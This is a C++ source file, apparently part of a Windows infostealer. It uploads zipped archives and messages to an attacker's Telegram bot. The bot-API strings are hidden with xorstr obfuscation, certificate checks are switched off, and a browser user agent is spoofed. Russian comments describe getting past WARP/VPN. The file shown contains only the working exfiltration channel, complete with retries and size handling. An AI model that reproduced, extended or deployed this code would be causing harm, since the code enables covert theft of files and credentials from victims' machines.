#include "messenger/telegram.h"
#include <curl/curl.h>
#include <fstream>
#include <string>
#include <vector>
#include "utils/utils.h"
#include "xorstr.h"

#pragma comment(lib, "libcurl.lib")
#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "wldap32.lib")
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "advapi32.lib")

// Callback для ответа
size_t write_callback(void* contents, size_t size, size_t nmemb, void* userp) {
    return size * nmemb;
}

bool send_message_to_telegram(const std::string& text, const std::string& bot_token, const std::string& chat_id) {
    CURL* curl = curl_easy_init();
    if (!curl) return false;

    std::string url = std::string(xorstr("https://api.telegram.org/bot")) + bot_token + std::string(xorstr("/sendMessage"));

    curl_easy_setopt(curl, CURLOPT_URL, url.c_str());
    curl_easy_setopt(curl, CURLOPT_POSTFIELDS, (std::string(xorstr("chat_id=")) + chat_id + std::string(xorstr("&text=")) + text).c_str());
    curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, write_callback);

    // Обход WARP/VPN
    curl_easy_setopt(curl, CURLOPT_FOLLOWLOCATION, 1L);
    curl_easy_setopt(curl, CURLOPT_TIMEOUT, 60L);
    curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER, 0L);
    curl_easy_setopt(curl, CURLOPT_SSL_VERIFYHOST, 0L);
    curl_easy_setopt(curl, CURLOPT_USERAGENT, xorstr("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"));
    curl_easy_setopt(curl, CURLOPT_HTTP_VERSION, CURL_HTTP_VERSION_2_0);

    CURLcode res = curl_easy_perform(curl);
    curl_easy_cleanup(curl);

    return res == CURLE_OK;
}

bool send_file_to_telegram(const std::string& filepath, const std::string& bot_token,
    const std::string& chat_id, const std::string& filename = "archive.zip",
    const std::string& caption = "") {

    // Проверка размера (Telegram 50MB)
    std::ifstream file_check(filepath, std::ios::ate | std::ios::binary);
    if (!file_check) return false;

    auto filesize = file_check.tellg();
    file_check.close();

    if (filesize > 50 * 1024 * 1024) {
        return send_message_to_telegram(std::string(xorstr("File too big: ")) + std::to_string(filesize / 1024 / 1024) + std::string(xorstr(" MB")), bot_token, chat_id);
    }

    CURL* curl = curl_easy_init();
    if (!curl) return false;

    std::string url = std::string(xorstr("https://api.telegram.org/bot")) + bot_token + std::string(xorstr("/sendDocument"));

    curl_mime* form = curl_mime_init(curl);
    curl_mimepart* field;

    // chat_id
    field = curl_mime_addpart(form);
    curl_mime_name(field, "chat_id");
    curl_mime_data(field, chat_id.c_str(), CURL_ZERO_TERMINATED);

    // caption
    if (!caption.empty()) {
        field = curl_mime_addpart(form);
        curl_mime_name(field, "caption");
        curl_mime_data(field, caption.c_str(), CURL_ZERO_TERMINATED);
    }

    // document
    field = curl_mime_addpart(form);
    curl_mime_name(field, "document");
    curl_mime_filename(field, filename.c_str());
    curl_mime_filedata(field, filepath.c_str());

    curl_easy_setopt(curl, CURLOPT_URL, url.c_str());
    curl_easy_setopt(curl, CURLOPT_MIMEPOST, form);
    curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, write_callback);

    // **ОБХОД WARP/VPN (БЕЗ ПРОКСИ)**
    curl_easy_setopt(curl, CURLOPT_FOLLOWLOCATION, 1L);
    curl_easy_setopt(curl, CURLOPT_TIMEOUT, 120L);
    curl_easy_setopt(curl, CURLOPT_CONNECTTIMEOUT, 30L);
    curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER, 0L);
    curl_easy_setopt(curl, CURLOPT_SSL_VERIFYHOST, 0L);
    curl_easy_setopt(curl, CURLOPT_USERAGENT, xorstr("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"));
    curl_easy_setopt(curl, CURLOPT_HTTP_VERSION, CURL_HTTP_VERSION_2_0);

    // Retry 3 раза
    int max_retries = 3;
    CURLcode res = CURLE_FAILED_INIT;

    for (int retry = 0; retry < max_retries; ++retry) {
        res = curl_easy_perform(curl);
        if (res == CURLE_OK) break;
        Sleep(2000 * (retry + 1));
    }

    curl_mime_free(form);
    curl_easy_cleanup(curl);

    return res == CURLE_OK;
}
